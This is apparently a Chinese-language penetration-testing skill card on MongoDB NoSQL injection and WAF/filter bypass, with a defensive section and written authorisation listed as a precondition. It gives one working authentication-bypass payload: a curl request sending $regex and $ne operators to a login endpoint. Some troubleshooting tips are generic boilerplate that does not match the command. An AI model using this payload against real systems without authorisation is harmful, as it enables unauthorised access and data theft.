---
title: "NoSQL 注入（MongoDB）"
severity: high
product: ""
versions: ""
ports: ""
keywords: "nosql,注入,mongodb,next-gen,appsec,nosql-injection-bypass,md,｜web应用安全·绕过阶段｜nosql,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/nosql-injection-bypass.md"
---

# NoSQL 注入（MongoDB）

> 域：Web应用安全 · 阶段：绕过 · 难度：进阶
> 定位：NoSQL 注入（MongoDB） —— 过滤/WAF 绕过

## 目标与场景
$where/$ne 操作符注入绕过认证或拖库：JSON 与 URL 两种注入位都要测。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 过滤绕过：$regex 替代 $ne / 聚合管道注入
curl -s -H 'Content-Type: application/json' -d '{"user":{"$regex":"^ad"},"pass":{"$ne":""}}' http://target/login
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：nosql-injection
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
